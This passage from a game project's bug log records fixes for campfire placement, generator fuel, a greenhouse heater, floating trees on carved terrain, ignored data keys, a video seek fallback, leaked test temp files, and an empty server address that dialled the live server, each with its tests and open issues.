- **A2: the wrong first refusal aboard.** A Campfire cast, or placed by hand, aboard outside
  your plot was told to build "only inside your own plot (your home)", which sent the player
  home to be refused there as "never aboard", and told a guest nothing true. The outdoors
  refusal now comes first, aboard or anywhere, in the placing hint
  (`build_place::place_refusal_hint`) and in the cast (`build_place::cast_spot`, which lets
  the build refuse it with the outdoors words).
- **A3:** the Crafting page's structures help said a taken-down piece's "materials come
  back"; it now says a fire gives back only its stones and the whole logs it has not burned.
- **A4:** the fire guide's "Nothing else burns" sat beside the generator guide's 1.125 L an
  hour; it now says nothing catches fire, and that the generator burns its own fuel.
- **A5: a campfire saved while still a scaffold came back lit with all its logs after any
  time away**, while a finished one burned down. The offline catch-up does model build
  progress, so a scaffold the time away finished now carries how long ago that was
  (`construction::FinishedWhileAway`), and the ConstructionSystem lights it then and burns
  that time off its logs.

Tests, each seen red on the code before the fix: `a_roof_is_never_built_over_a_campfire` (the
roof's build answered "Building Wood Roof..."), `a_campfire_is_never_built_under_a_roof_going_up`
(the campfire's answered "Building Campfire...") (`crates/humanity-systems/src/construction/mod.rs`);
`a_wall_between_a_fire_and_a_person_stops_its_warmth` ("behind the wall: 82.5 W/m2",
`fires.rs`); `an_outdoors_piece_hears_its_outdoors_refusal_before_the_plot_rule` and
`a_campfire_cast_outside_your_plot_hears_the_outdoors_words` (`src/engine/build_place.rs`,
red with the plot rule checked first: "Placing Campfire: you can build only inside your own
plot (your home)"); `a_campfire_finished_while_away_has_burned_since` (`src/save_load.rs`, an
hour away: 7200 s of fuel left, expected 3604). The guides that describe the campfire or
taking a piece down were brought into line: emergency_shelter, heating_a_home_safely,
making_and_controlling_fire, heat_and_how_it_moves, what_to_do_when_you_are_lost,
roofs_and_keeping_water_out, repairing_a_building and salvage_and_reuse.

**Still open:** the campfire gives NO LIGHT. The renderer's point lights are not
evaluated in the celestial pass, where a planet's ground and everything built on it is
drawn (that pass's light count is 0 by design since v0.1155, `80-fragment-shared.wgsl`),
so a campfire light needs renderer work, not a data entry. Also not modelled: smoke,
sparks or spreading, carbon monoxide, and needing a light (tinder, a match, the Campfire
Kit) to start or relight it. In the Normal play mode nobody leaves the ship, so there the
ability is always refused; it can be used only where the Dev travel tools reach a planet.

## BUG-154: the backup generator runs on Paint, Glue or Crude Oil (FIXED (merging in v0.1463.0), found 2026-10-04)

**Seen (the same check, confirmed):** the generator burns whatever flammable-class item is
in its drum (`crates/humanity-systems/src/electrical.rs`, `fuel_ok`: any item whose class is
"flammable"). Crude Oil, Glue and Paint are all that class (`data/items.csv`), the drum
accepts them, and the Store button offers them, so the house runs on a can of paint. A real
generator burns the fuel its engine is made for (gasoline, diesel or propane), and the fuels
guide teaches exactly that.

**Fix:** a generator names the fuels its engine burns, as data: `fuels` on its `Generator`
power role (`crates/humanity-ship/src/machines.rs`; item ids from `data/items.csv`). Both homes'
`generator_portable` names `fuel_refined_0`: its own item calls it a "Gasoline electric
generator", the game has no gasoline item, and Refined Fuel, the fuel refinery's product, is
the one that stands for it. The spawn puts the list on the generator's entity
(`ecs::components::BurnsFuels`, `src/engine/home_spawn.rs`), and from there only those fuels
run it (`crates/humanity-systems/src/electrical.rs`), its drum takes only those whatever asks (the Store
action in `src/lib.rs`, harvest surplus in `crates/humanity-systems/src/farming/mod.rs` and a machine's own
craft output in `crates/humanity-systems/src/crafting/mod.rs`, all through `containers::vessel_takes_item`),
and its Store buttons offer only those (`containers::store_offers`, the card's list moved
out of `src/lib.rs`). A fuelled generator whose data names no fuel burns nothing and its
drum takes nothing, with a warning at spawn: no fuel can safely be assumed for it, and
guessing from a class is what put the paint in. Tests, each seen red on the old rule first:
`systems::electrical::tests::paint_in_the_drum_makes_no_power` (it ran on Paint; the test
checks Glue and Crude Oil too), `a_generator_that_names_no_fuel_burns_nothing` (it ran on
Refined Fuel with no list),
`systems::inventory::containers::tests::a_generators_drum_offers_only_its_fuel` (the drum
offered Crude Oil, Glue, Paint and Refined Fuel) and
`engine::home_spawn::tests::the_shipped_generator_burns_its_own_fuel_and_not_paint` (red
twice: the shipped data named no fuel, then, with the data in, the drum offered Paint). The
positive control, `systems::electrical::tests::the_generators_own_fuel_runs_it`, passes on
the old rule by design; it, the shipped-generator test and
`backstop_genset_runs_when_needed_and_burns_its_drum_dry` were seen red against a rule that
burns nothing, so the Paint test cannot pass merely because no genset runs.

## BUG-155: the greenhouse quest asks for a heater that does nothing (FIXED (merging in v0.1463.0), found 2026-10-04)

**Seen (the same check, confirmed):** the Greenhouse Construction quest's step reads
"Build a heater for temperature regulation" (`data/quests/farming.ron`, objective
`Craft(recipe_id: "build_heater")`), but no system gives a built heater any effect: it
warms neither the air, the plants nor the player. The heating guide says plainly that the
heater does nothing; the quest says the opposite. Worse than "does nothing": no machine
catalog had a `heater`, so the crafted `heater_0` could not even be placed.

**Fix (ba1ee5e0b):** the catalogs (`data/machines/home.ron`, `home_solo.ron`) carry a
`heater` machine, placed from `heater_0` like every machine: a 1,500 W electric ceramic
heater (the Lasko 754200), all of its draw heat, on a thermostat at 24 C (a game choice,
the middle of UGA Bulletin 792's 70 to 80 F days), heating only while the electrical sim
powers it and drawing its watts for the share of the time it runs. Its heat goes into the
air it stands in, a grow room's or fruiting tent's own, else the home's own air, through a
linear heat balance stepped with the airs' water and gases in the farming tick
(`crates/humanity-systems/src/farming/heat.rs`; numbers and sources in `data/garden/humidity.ron`, THE
HEAT): `C dtheta/dt = Q - G (theta - theta_around) - G_coil theta`, with G = U x walls and
ceiling (U 6.24 W/(m2 K), single glass, UGA B792's R 0.91, a labelled game choice for every
grow room) plus the room's air changes x its heat capacity (FAO-56's cp), and an air
handler's coil taking the warmth of the air it moves. A room's heat passes on to the home's
own air, which loses it through its walls and roof. Each air sits at its own temperature
(the station holds it there) plus what heaters add, and what reads that air reads the sum:
a grow room's humidity, every humidity setpoint, its CO2 and its pests; the home's air
space, so the body heat model inside the home and food spoilage; and the body feels a grow
room's own air where the player stands in one (`engine::survival_env::indoor_air`). The
Garden panel says what each heater is doing. The quest step now reads "Build a space heater
to warm a grow room's air". Tests, each seen red first (on the code before this, in
effect, by making `heat::heaters` find no heater, and by the mutation each test names):
`farming::heat_tests::a_powered_heater_warms_its_room_to_the_steady_state_worked_by_hand`
(300 m3: 1.054 C over, by hand), `one_heater_barely_warms_a_greenhouse_the_size_of_the_family_homes`
(0.163 C), `an_unpowered_heater_warms_nothing_and_asks_for_its_power`,
`the_thermostat_holds_its_setpoint`, `a_heater_outside_the_grow_rooms_warms_the_home_air_the_body_reads`,
`a_grow_rooms_heat_reaches_the_home_air_and_none_is_lost`, `the_heat_step_keeps_every_joule`,
`the_garden_panel_says_what_each_heater_is_doing`,
`the_greenhouse_quests_heater_warms_a_grow_rooms_air` (the quest's words, the recipe's item,
the catalog machine, spawned the way the engine spawns it),
`engine::survival_env::tests::indoors_the_body_feels_the_air_of_the_room_it_stands_in`, and,
with BUG-153's campfire merged, `a_heaters_warm_air_and_a_fires_warmth_add_up`: a heater
warms the air and a fire the surroundings, from that air, so the two add up and neither
replaces the other (seen red with the fire's warmth taken from a fixed 21 C).

**Still open:** the crops' growth does not answer an indoor room's temperature (indoors
they still grow as if every room were inside their range, so the heater warms the plants'
air, their humidity and their pests, but not their growth rate; a design call, because 17
crops' windows exclude the rooms' 21 C); only the air stores heat, so a heated room warms
and cools in minutes; every grow room is taken as single glass rather than its real walls;
rooms with no grow machine share the home's one air, so a heater in a bedroom warms the
whole home by a few hundredths of a degree; a heater's radiant warmth on a body beside it
is not modelled; the thermostat is set in data, not from a dial in the game
(docs/design/in-app-ops.md); heaters can be placed only aboard, not in a shelter built on
a planet (BUG-153's campfire is the planet side). `data/hvac.ron`'s other heat makers
have had machines since 2026-10-20 (commit "A heat pump and a wood stove heat the home"):
`heat_pump` (a Mitsubishi MSZ-FS09NA, 620 W for 2,815 W of heat, its COP off its sheet's
table at the station air's temperature, charged only its draw) and `wood_stove` (an
EPA-certified Drolet Escape 1800, 13,040 W on 4.07 kg of Wood Logs an hour from its own
firebox, which takes only Wood Logs; its fire takes its oxygen from the home's air and its
exhaust goes up a flue that is not itself modelled), both in both homes' catalogs, built at
a workbench and placed from the Life support tab. The never-registered `HvacSystem`
(`crates/humanity-systems/src/hvac.rs`), superseded by this, was deleted the same day.

**Review fixes (2026-10-05, the second seam review of the day's merges):**
- *The time away charged a placed heater its full 1,500 W every hour.* While the player
  is away the power ledger charges the home's machines the Usage meter's day averages
  (`crafting::away::day_power_balance`), and the meter cannot see the air a heater stands
  in, so it charged every heater its full draw: 36 kWh a day, even in a fruiting tent,
  where its thermostat runs it about an eighth of the time. A static `average_watts` like
  the other controller-driven machines' would be right in one kind of place only (the
  heater runs flat out in every grow room and in the home's own air, an eighth of the time
  in a tent), so the heater is metered by its thermostat instead: the save keeps what each
  heater was drawing, its watts for the share of the time its thermostat ran it
  (`WorldSave::heater_draw_w`, by machine instance id, from `crafting::away::heater_draws`),
  and the time away charges each heater that in place of the meter's figure: about 182 W
  in a mushroom rack's fruiting tent (it loses about 61 W a degree held 3 C over its 21 C:
  53.1 through its walls and top, 7.6 with its fresh air), the full 1,500 W in a grow room
  or the home's own air, which it never warms to 24 C. A heater with no saved draw (placed
  since the save, or a save from before this) keeps the meter's full draw, and so does one
  saved before the air step measured it. The Construction page's Usage meter still charges
  the full draw: it is a design-time meter with no air to read. Test:
  `farming::heat_tests::the_time_away_charges_a_heater_what_its_thermostat_ran_it_at`: two
  of the shipped heaters, spawned as the engine spawns them, one in the shipped fruiting
  tent and one in a greenhouse-sized grow room, run by the farming tick, saved through JSON
  and resumed an hour later (`resume_home`) with the shipped family home; the time away's
  balance is better than the meter's by the tent heater's unused 1,318 W in both life
  support modes. Seen red with the saved draws ignored, the code before this in effect:
  "Station-supplied: the time away charges the heaters 0.0 W less than their full draw,
  not the tent heater's unused 1317.8 W"; and with the save not keeping them: "the save
  has heater_tent's draw: {}".
- *The add-up test could not fail for the real path.*
  `engine::survival_env::tests::a_heaters_warm_air_and_a_fires_warmth_add_up` built its
  own context from `indoor_air` and `warmed_by_fires`, a combination `publish` never made:
  its inside-the-home branch had no fire term. That branch is now
  `survival_env::inside_home_context`, which puts the warmth of any fire the player can see
  (`fire_warmth`, which is 0 aboard today) on top of the air where they stand, so a fire
  that ever burns aboard adds to a heater's air instead of being dropped; and the test
  calls it. Seen red on the branch as it was, moved there unchanged: "the fire's warmth on
  top of the heater's air (left: 22.05, right: 42.179012)". Also red with
  `warmed_by_fires` taking the radiant temperature from a fixed 21 C (left: 41.318604).
- *Heat and How It Moves* said a heater warms "the air of the room it stands in", a few
  degrees in a small room. That is true only in a grow room or a fruiting tent, the only
  airs the game keeps apart; it now says which airs those are and what one heater does in
  each (an eighth of the time in a tent at 24 C; flat out and about 1 C in a 300 m3 grow
  room, 0.16 C in the greenhouse; a few hundredths of a degree on the home's whole air from
  a bedroom or the kitchen), as Heating a Home Safely already did. The heater's own card
  (its `air` stat in `data/machines/home.ron` and `home_solo.ron`) said the same thing and
  now reads "warms the air it stands in, a grow room's or a tent's, else the whole home's,
  up to 24 C".

## BUG-156: trees float in the air beside the Silverdale waterfront (FIXED 2026-10-05, found 2026-10-05)

**Seen:** in v0.1459.0's probe capture of the new vantage `silverdale-home-marker`
(`.probe-rig/sweeps/20261005-071141/silverdale-home-marker.png`, the right third of the
frame): a stand of full-geometry trees west of the camera is drawn with its trunks ending
in open sky, well above the hillside behind them, leaning only by the camera's upward
pitch. The vantage starts the camera 300 m up, then stands on the ground 200 m north of
the Dyes Inlet waterfront and settles for 8 s before the capture. The HUD in that capture
reads "Alt 18 m": the eye was floating too.

**Measured: not a teleport artifact; trees there floated for anyone, and so did the
player.** A diagnostic build of v0.1462.1 carried a new readout (`{"tree_ground":"1"}`
writes `debug/tree_ground.json`: every near tree's base and the eye against the patch
actually drawn under them, at that patch's own depth with the region carve, plus the
finest ground and the surface the harvest sampled; `src/engine/tree_ground.rs`), run by
probe-sweep at the operator's graphics (trees as models out to 400 m, density 0.2),
arriving three ways:

| arrival | on-screen trees | base above the drawn ground | eye above the drawn ground |
|---|---|---|---|
| the vantage as written (300 m park, `stand`, 8 s) | 54 | +28.7 to +39.9 m, median +36.8 | 18.9 m |
| the same, settled 60 s | 53 | +28.7 to +39.9 m | 40.1 m |
| on foot: `stand` 500 m north, `walk`, then forward held 100 s (`hold`, below; about 390 m walked, the harvest re-run all the way) | 90 | +31.4 to +38.4 m, median +37.5 | 25.0 m |

Captures and readouts: `.probe-rig/sweeps/20261005-bug156-pre/` (with the vantage file it
ran). Per tree, every base sat EXACTLY on the elevation formula without the region carve
(0.00 m), and the carve put the drawn ground 34.7 to 38.6 m lower under the on-screen
trees. The level of detail played no part: with no tile tier installed every drawn patch
and the harvest were at depth 13 (the base-only cap, 54 m triangles), and the finest
ground differed from the drawn face under the trees by -0.3 to +1.0 m.

**Cause:** `DrawnPatchSurface` (`crates/humanity-terrain/src/drawn_surface.rs`), the sampler everything that
stands on the ground goes through (the near-tree harvest's bases, the grass harvest's
bases, the walk clamp, and `planet_build::Ground`, so `stand` and building on a planet),
carried its own copy of the elevation formula, written in v0.1091, before the region water
carve (v0.1149) and the region DEM (v0.1153). `build_patch_mesh` and
`drawn_elevation_normalized` apply the carve, whose first step REPLACES the elevation with
the region's ~13 m survey; this copy never did. Near the Dyes Inlet waterfront the coarse
grid (0.05 degree cells) plus detail noise sits 34 to 45 m above the survey, so the trees
and the player stood that far above the ground actually drawn. The eye did not even stay
there: the walk clamp stands on the drawn surface only within 40 m of the field ground
(`DRAWN_GROUND_MAX_ALT_M`) and on the field above that, so it wandered between the two
(the three readings above). The v0.1153 commit said patches, the walk clamp, grass and the
tree streams "all agree by construction"; only the patches and the region grids did. Every
region with a DEM (Silverdale, Seattle Center) was affected, however the player arrived.

**Fix:** one formula, `planet_chunks::drawn_elevation_at_depth` (base, depth-gated detail,
then the region carve and DEM), now called by `build_patch_mesh`,
`drawn_elevation_normalized` and `DrawnPatchSurface`, so the copies cannot part again.
`DrawnPatchSurface` snapshots the published carve masks when it is built, as a patch build
does (`with_carve` lets a test hand in its own set). Outside the regions nothing moves: the
shared function was checked bit for bit against the copies it replaced (42,129 samples over
the globe and over Silverdale at nine depths, with and without the masks; a scratch test,
not kept), and the existing Fuji and Amazon ground gates pass unchanged. After the fix
(`.probe-rig/sweeps/20261005-bug156-post/`), all four arrivals (the canonical vantage, the
two settles and the walk-in) read every on-screen tree (53, 53, 53 and 56) at -0.11 to
-0.23 m against the drawn ground, which is the designed quarter-root-flare sink, none
floating, and the eye at 1.750 m above it.

**Tests, each seen red first** (`terrain::drawn_surface::region_tests`, the new file
`crates/humanity-terrain/src/drawn_surface_region_tests.rs`: the shipped Silverdale region and DEM, published
under a test lock, `water_carve::PublishedForTest`, and measured against the real built
patch mesh):
- `the_drawn_surface_is_the_drawn_mesh_inside_a_dem_region`: red at 45.04 m off the built mesh
  over 226 probes at depths 17 and 20; now 0.0000 m, while the uncarved control stays 45.04 m off.
- `trees_stand_on_the_drawn_ground_beside_the_silverdale_waterfront`: red with 306 of 306
  trees floating +34.1 to +39.6 m; now -0.24 to -0.11 m, none floating.
- `the_player_stands_on_the_drawn_ground_in_silverdale`: red at 44.7 m from one body height;
  now 0.000 m.

**Probe-level check:** `silverdale-home-marker` now carries `ground_probe`: probe-sweep asks
for the readout after the capture, keeps `<id>-tree-ground.json` beside the PNG, and fails
the vantage when an on-screen tree floats more than 0.3 m, sinks more than 1 m, or the eye
is not 1.75 m above the drawn ground (`scripts/lib/tree-ground-check.js`;
`scripts/tests/tree-ground-check.test.js` in `just rig-tests`, each judgement shown failing
with its check removed). Red first: the pre-fix sweep failed all three vantages on it.

**New rig tools:** `{"hold":"forward","hold_s":"100"}` presses movement keys through the
controller's own action path for that long (`src/engine/rig_walk.rs`), so a capture can
arrive on foot the way a player does; `probe-sweep.js --vantages FILE` runs a one-off
vantage list.

**Still open:**
- The near trees all stand on the surface of the FINEST drawn depth (the harvest anchors to
  the max drawn depth and re-harvests when it changes). With the tile tier installed the
  patches far from the camera draw coarser than that, so a far tree can sit off its own
  patch by that patch's level-of-detail error; the readout's per-tree `leaf_depth` and
  `gap_drawn_m` will show it. On this machine (no tiles) every patch was depth 13 and the
  gap was the sink alone. Re-grounding each tree on the leaf drawn under it would close it.
- The harvest does not re-run when a terrain tile arrives (only on 12 m of movement or a
  max-depth change), so on a machine with tiles the bases can lag a tile arrival.
- Inside a DEM region the patches still stop at the base-only depth 13 when no tile tier is
  installed: the 13 m survey is drawn with 54 m triangles, up to about 2 m off the finest
  ground under these trees, and the region's buildings and roads stand on the finest ground,
  not on that coarse face.

## BUG-157: two data files are silently ignored: their field names do not match the code that reads them (FIXED v0.1462.0, found 2026-10-05)

**Seen (by the leaving-the-ship design proposal, confirmed):** `data/docking.ron` writes
`docking_ports: [...]` and `docking_procedures: [...]`, but `crates/humanity-systems/src/docking.rs` reads
`ports` and `procedures`; `data/transportation.ron` writes `space: [...]`, but
`crates/humanity-systems/src/transportation.rs` reads `space_infrastructure`. Every one of those loader
fields is `#[serde(default)]`, so each mismatched list loads as EMPTY with no error and no
warning: the ports, procedures and space infrastructure written in the data never reach
the game. Three module headers also name data files that do not exist (`data/vehicles.csv`,
`data/ship_classes.csv`, `data/propulsion.csv`).

**Fix:** the data keys renamed to the loaders' names (ports, procedures,
space_infrastructure; no aliases, nothing else read the old names), with
`docking::tests::the_shipped_docking_file_fills_every_list` and
`transportation::tests::the_shipped_transportation_file_fills_every_list`, both seen red
first (the ports and the space infrastructure arrived empty). The three module headers now
say what loads (or that nothing does yet). Both systems are still unwired scaffolds, so
nothing in the game changed. Still open, the class: a lint that every top-level key in a
shipped RON file is a field its loader knows.

## BUG-158: a seek that falls back to decoding from the top shows the clip from its first frame on the way (FIXED next release, found 2026-10-05)

**Seen (while fixing BUG-152):** when a seek finds no keyframe in its rewind window (a
long-GOP file we did not encode), the decode pass retries from the top of the file
(`PassEnd::RetryFromStart`) so the seek always arrives. Its own comment says the retry
lets "the pts filter drop everything before the target", but `decode_thread` hands the
retry `start_s = 0.0`, and `start_s` is both where the demuxer repositions and where the
pts filter starts keeping frames. So the retry queues every frame from the first one, and
as each is at or before the clock (which already stands at the target) the screen plays
the clip from its start at decode speed before it lands, while the sound has already
jumped. With the clock held at a 1.5 s target on the test fixture, the first frame the
player hands out after the seek is the one at 0 s (3 of 3 runs).

**Fix:** `decode_pass` takes the target and a separate `from_top` flag
(src/media/mod.rs): the retry skips only the reposition and still queues nothing older
than the target, which is what its comment always said it did. The screen now holds the
last picture while the retry decodes its way to the target, then lands on the first frame
at or after it, exactly as the fast start does (the next frame for a target between two;
none, so the picture stays, for a target after the last frame).
`a_seek_with_no_keyframe_in_the_window_still_arrives` requires the first frame after the
seek to be the frame at the target, as the other seek tests do; seen red before the fix
with the message above, green 3 of 3 after, and 20 of 20 loaded runs of the six seek
tests (96 burner threads, two test processes at once) passed with it.

## BUG-159: the tests leave their temporary databases and files behind (FIXED, merging in v0.1463.0; found 2026-10-05)

**Seen (by the BUG-152 fix, counted):** the system temp folder held about 182,000 entries,
174,578 of them `hum_*` files left by test runs (76,906 SQLite databases). Fifty-four test
files each build their own path (`std::env::temp_dir().join(format!("hum_..."))`) and
nothing deletes it afterwards, so the pile grows with every `just verify` and every
worktree agent's test run. It did not cause BUG-152's timeouts (opening a file there is
as fast as in an empty folder), but it is disk and directory growth with no end.

**Why nothing deleted them:** most of those tests did end with `remove_file(&path)`, but it
ran while the test still held the database open, which Windows refuses (SQLite opens its
files without delete sharing), and nothing ever removed the `-wal` and `-shm` beside it. A
relay a test starts holds its database in its tasks, which the test's runtime drops only
after the test body (and anything in it) is gone.

**Fix:**
- `crates/humanity-core/src/test_temp.rs` (test builds only): `db(tag)`, `file(tag, ext)`, `path(tag)` and
  `dir(tag)` hand out `hum_<tag>_<pid>_<nanos>_<n>` paths in the temp folder as a guard
  (`TempPath`, derefs to `Path`) that deletes the file with its `-wal`, `-shm` and
  `-journal`, or the folder, when it is dropped, also while a failed assertion unwinds the
  test. A delete that fails because something still has the file open is kept and tried
  again at every later guard drop and once more at exit (an `atexit` hook); whatever is
  still open then is named on stderr.
- The relay's storage keeps the guard inside itself: `Storage::open_temp(tag)`,
  `open_temp_dir(tag)` (a `relay.db` in a folder of its own) and `open_sharing(&guard)`, a
  `#[cfg(test)]` field declared last so it is dropped after the writer and the read pool
  have closed the file. A relay a test starts deletes its database when its last task
  lets go of it. The plots tests that restart a relay on one file share one guard among the
  relays (`plots_db`, `relay_on`), so the file outlives every relay on it.
- 85 path-building sites in 59 files moved onto it: every `hum_*` one, plus the four
  `hos_*` helpers that leaked too (storage.rs, file_browser.rs, own_home.rs,
  ship_structure.rs `temp_path`). The hand-written `remove_file` / `remove_dir_all` lines at
  the ends of tests went; moves.rs keeps its `remove_dir_all`, which is part of the test.
- `test_temp::tests::a_dropped_guard_deletes_what_it_made_even_when_the_test_panics`, seen
  red with the delete taken out of `Drop`: "the guards left these behind after the test
  panicked: [...hum_guard_db_..._2.db-wal, ...db-shm, ...db-journal, ...db,
  ...hum_guard_dir_..._5, ...hum_guard_file_..._6.ron]".
  `a_database_still_open_when_its_guard_drops_goes_once_it_closes`, seen red on Windows
  with the retry taken out: "the database its guard could not delete while open was still
  there after it closed".
- `just clean-test-temp` (scripts/clean-test-temp.js): deletes the `hum_*` entries in the
  temp folder nothing has touched for a day, refuses while cargo, rustc or a test binary
  runs, and prints the count and the space (`--dry-run`, `--dir <folder>`, `--days <n>`).
  Its tests (scripts/tests/clean-test-temp.test.js, added to `just rig-tests`) work in
  scratch folders only; seen red with the age check taken out.

**Measured:** before the fix, every full test run left 740 entries in the temp folder (288
databases, 191 `-wal`, 191 `-shm`, 70 folders): the leftovers of 239 `cargo test --features
native --lib` runs and 82 relay-only runs already there, grouped by the process id in their
names (median 738 and 734 over the last 20 of each). After it, `cargo test --features native
--lib` (3,152 passed) and `just verify-relay` (2,235 passed) left 0 each.

**Still to do:** the old pile (186,523 `hum_*` entries on 2026-10-05) goes with one
`just clean-test-temp` when no build or test run is going. Left on their own names: 24
test paths in 9 files (machines.rs, persistence.rs, save_load.rs, home_structure.rs,
stars.rs, terrain_tiles.rs, assets/mod.rs, cosmos.rs, plant_pass.rs) that delete their own
files when they pass, so they leave something only when a test fails, and the recipe does
not sweep their names; host_node.rs's scratch path, which a passing test never creates; and
tests/federation_two_relays.rs, an integration test, which cannot see a `#[cfg(test)]`
module of the library.

## BUG-160: an empty server address turns into the live server, and five rigs sent one (rigs FIXED v0.1462.0; the game FIXED, merging in v0.1463.0; found 2026-10-05)

**Seen:** v0.1462.0's screens check failed `no_builtin_data`. Its game identified on the
live server (wss://united-humanity.us/ws), read its chat, tried to join its shared world
and was refused its ship, although the rig had pinned the sandbox's config to a dead
loopback port (http://127.0.0.1:9; scripts/lib/rig-gameplay.js). Two faults together:

1. **The rigs (FIXED v0.1462.0).** Five rigs (boot-timing, make-clips, photograph-home,
   probe-sweep, verify-screens) sent `{ server_url: "" }` in their autopilot request, and
   the game applies that over the pinned config (src/engine/ipc.rs,
   `poll_autopilot_request`). They now send no address, so the pin stands. A rig test,
   "no rig's autopilot request sends an empty or public server address"
   (scripts/tests/rig-gameplay.test.js), refuses either in any rig's request; the one
   deliberate clear, verify-live-screen's "No server set" step, carries the marker
   `rig-clears-server:`. Seen red first: run over the committed scripts, the check listed
   all six. The screens check then passed on the same build.
2. **The game, within one session (FIXED, merging in v0.1463.0).** Drawing the chat page's connect form filled an empty
   server address with the live server's (src/gui/pages/chat/left_panel.rs, `if
   state.server_url.is_empty() { state.server_url = "https://united-humanity.us" }`), and
   the auto-connect then dials it. So a player who cleared their server is put back on the
   live server just by opening Chat, without pressing anything. Now the form writes no
   server: the empty field shows the official server as a suggestion (`OFFICIAL_SERVER`),
   and only the Connect button turns an empty address into it. The test
   `drawing_the_connect_form_sets_no_server` (src/gui/pages/chat/left_panel.rs) draws the
   form with no server set and checks none is set, nothing may dial, the form was drawn and
   the field shows the suggestion. Seen red first with the old line in place: "drawing the
   connect form set a server" (left: "https://united-humanity.us", right: "").
3. **The game, across a restart and at the edges (FIXED, merging in v0.1463.0).** A review
   of item 2 the same day found it held only within one session, with three gaps (B1 to
   B3); closing the first turned up two more (B4, B5). Each has a test, seen red first:
   - **B1, a restart brought the server back.** `AppConfig::apply_to_gui_state`
     (src/config.rs) skipped an empty saved address (BUG-025's guard, from when a fresh config
     was written full of empty strings), so GuiState's default, the official server, came
     back at the next launch and the auto-connect dialled it once the identity was unlocked.
     Now the saved address means what it says: an empty one is no server, and a restart
     keeps it. A config that never held an address (the field absent, or a file that does not
     parse and loads as `AppConfig::default()`) reads as the official server through the
     field's own default, `default_server_url`, and a fresh install with no config file
     applies nothing (`AppConfig::load_if_exists`) and keeps GuiState's default, as before.
     One constant names that server, `gui::OFFICIAL_SERVER` (src/gui/connections.rs).
     `a_cleared_server_address_survives_a_restart` (src/config.rs, `server_address_tests`)
     clears the address, saves, loads into a fresh state and unlocks: the address is empty
     and nothing may auto-connect, while the same restart with an address may. Seen red on
     efe55abad: "a restart put a server in the cleared address" (left:
     "https://united-humanity.us", right: ""). `a_fresh_install_starts_on_the_official_server`
     holds the fresh install and the config without the field to the official server; it
     passed before the change, and was seen red with the empty address applied and no default
     for the field: "a config that never held an address came back with no server" (left:
     "", right: "https://united-humanity.us"). The test that pinned the old meaning,
     `a_config_holding_dev_and_the_default_home_keeps_them_through_a_load_and_a_save`, used
     `"server_url":""` as a stand-in for the operator's config; it now holds the official
     server, as his file does, and checks that it comes through the load and the save.
   - **B2, the sign-up note for the wrong server.** The connect form looked the BUG-135 note
     ("pressing Connect signs you up again") up for the field's text, which finds nothing for
     an empty field, while Connect then dialled the official server and, after an erase
     there, signed a new account up without the note having been shown. One function,
     `gui::connect_target` (the field's address, or the official server for an empty field),
     now answers both. `an_empty_field_shows_the_erase_note_of_the_server_connect_dials`
     (src/gui/pages/chat/left_panel.rs) draws the form headlessly. Seen red on efe55abad: "the
     erase note of the server Connect dials is not shown".
   - **B3, the backoff reconnect.** It dialled whatever the field held when its countdown ran
     out: "/ws" for an empty one, failing again and again. It now asks
     `GuiState::backoff_reconnect_runs` (src/gui/connections.rs), which does nothing with no
     server, as `may_auto_connect` does; both read "no server" from `has_server` (an address
     of only spaces is none). lib.rs changed by its condition only.
     `the_backoff_reconnect_never_dials_an_empty_address`; seen red with the countdown's
     condition as on efe55abad: "the backoff reconnect ran with no server set".
     `the_dialling_paths_ask_these_decisions` reads lib.rs and engine/bg_connections.rs to
     hold both dialling paths to their decisions; seen red on efe55abad: "the backoff
     reconnect does not ask backoff_reconnect_runs" (left: 0, right: 1).
   - **B4, the saved servers (found closing B1).** The background pump dials every saved
     server at boot (src/engine/bg_connections.rs), and the official server is saved the
     first time it connects (lib.rs), so after B1 alone a restart with no server still put
     the person on the live server, as a background link: the path that took the rig
     sandboxes there in item 1. The pump now asks `GuiState::may_dial_saved_servers`: nothing
     until a server is chosen this session (one was dialled, or an address is set and
     dialling is not held). `a_restart_with_no_server_dials_no_saved_server` (src/config.rs);
     seen red with the pump as on efe55abad: "a restart with no server dialled the saved
     servers in the background".
   - **B5, typing (found the same way).** After a restart with no server, the first letter
     typed into the empty field made the address non-empty, so the auto-connect dialled it
     ("h/ws") and the background links followed; within a session, an address typed during
     a backoff countdown was dialled, finished or not, when the countdown ran out. Now an
     edit of the Server field holds the auto-connect and the backoff until Connect, as a
     Disconnect does (`GuiState::hold_dialling_until_connect`; a saved server's row and an
     unlock lift it too). `typing_into_the_empty_server_field_waits_for_connect`
     (src/gui/pages/chat.rs: left_panel.rs stands at its line budget) loads a config with no
     server, unlocks, clicks the field and types "h", headlessly; seen red with B1's change
     and the edit holding nothing: "the first letter typed after a restart with no server
     was dialled".
4. **The typing hold, its own state (FIXED, merging in v0.1463.0; the second seam review of
   2026-10-05, items 3 and 10).** B5's hold set the Disconnect flag (`ws_manually_disconnected`)
   on any edit of the Server field, whether or not a connection was up or coming up (the form
   shows while a socket opens and while a dropped one waits to reconnect). Connect, and a saved
   server's row, park the active connection first, and the flag went with it; the connection
   that stayed kept it. A link marked that way is never re-armed or redialled
   (engine/bg_connections.rs, engine/frame_ws_poll.rs). So on server A, typing B and pressing
   Connect left A with no reconnect after its next drop (every deploy restarts the relay), and
   its chat and DMs stopped for the session; a letter typed and deleted while A's socket opened
   did the same to A itself; and an address typed while A waited to reconnect stopped A's
   reconnect. Now the hold is its own state (`GuiState::server_field_draft`) and holds only the
   dialling of the typed address. What the app dials by itself is `dial_address`
   (src/gui/connections.rs): the field's address, or, while an address is being typed over a
   connection, that connection's own server, so the backoff reconnect redials the dropped
   connection and never the draft. lib.rs's auto-connect and backoff reconnect dial it, the
   self-hosted fast path (frame_ws_poll.rs) compares it, and the DM store is loaded under it
   (engine/dm.rs `ensure_dm_store`), so a DM row opened while a draft sits in the field does
   not load the draft's store, which would take the connection's DMs once it is back up (no
   test: the store reads the real DM folder). A switch takes nothing of the hold along. When the connection comes up its form is gone, and the draft gives way to its
   address before any of its messages is filed (`active_socket_up`): the app reads the field as
   the active server (the messages, the DM store, the saved servers), so a draft left there
   filed them under the wrong server. An unlock no longer lifts the hold (an address never
   connected is not dialled by itself); Connect and a saved server's row do. The teardown of a
   dropped socket moved from frame_ws_poll.rs to `active_socket_dropped`, and the pump's
   per-link steps to `link_frame` and `redial_due` (bg_connections.rs), so the tests run the
   app's own steps. Tests in src/gui/pages/chat.rs, drawn, clicked and typed into headlessly,
   every address a loopback port nothing listens on, each seen red with the hold as on 347c8f77b:
   - `connecting_elsewhere_leaves_the_server_you_left_reconnecting_after_a_drop`: "A, parked
